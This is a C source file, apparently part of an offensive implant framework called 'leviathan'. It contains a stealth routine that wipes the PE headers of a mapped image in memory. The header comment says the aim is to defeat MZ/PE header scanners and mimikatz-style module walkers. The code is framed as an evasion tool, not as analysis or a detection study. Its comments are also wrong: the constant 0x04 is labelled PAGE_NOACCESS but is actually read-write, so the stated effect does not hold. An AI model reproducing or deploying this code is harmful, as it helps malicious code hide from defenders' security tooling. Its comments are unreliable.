#include "../include/leviathan.h"
/*
 * header_strip.c — strip PE headers from mapped images and relocate the
 * loader's notion of the entrypoint so the mapping looks like data.
 * Defeats MZ/PE header scanners and mimikatz-style module walkers.
 */
void lv_stealth5_header_strip(void*base){
 u8*p=(u8*)base;
 IMAGE_DOS_HEADER*dos=(IMAGE_DOS_HEADER*)p;
 IMAGE_NT_HEADERS*nt=(IMAGE_NT_HEADERS*)(p+dos->e_lfanew);
 DWORD old;
 /* zero DOS stub + headers; keep e_lfanew as 0 so it fails MZ check */
 VirtualProtect(p,nt->OptionalHeader.SizeOfHeaders,0x40,&old);
 memset(p,0,nt->OptionalHeader.SizeOfHeaders);
 VirtualProtect(p,nt->OptionalHeader.SizeOfHeaders,0x04,&old);/* PAGE_NOACCESS */
 /* loader will see InMemoryOrderLinks entry still, but base+0 is NOACCESS */
}
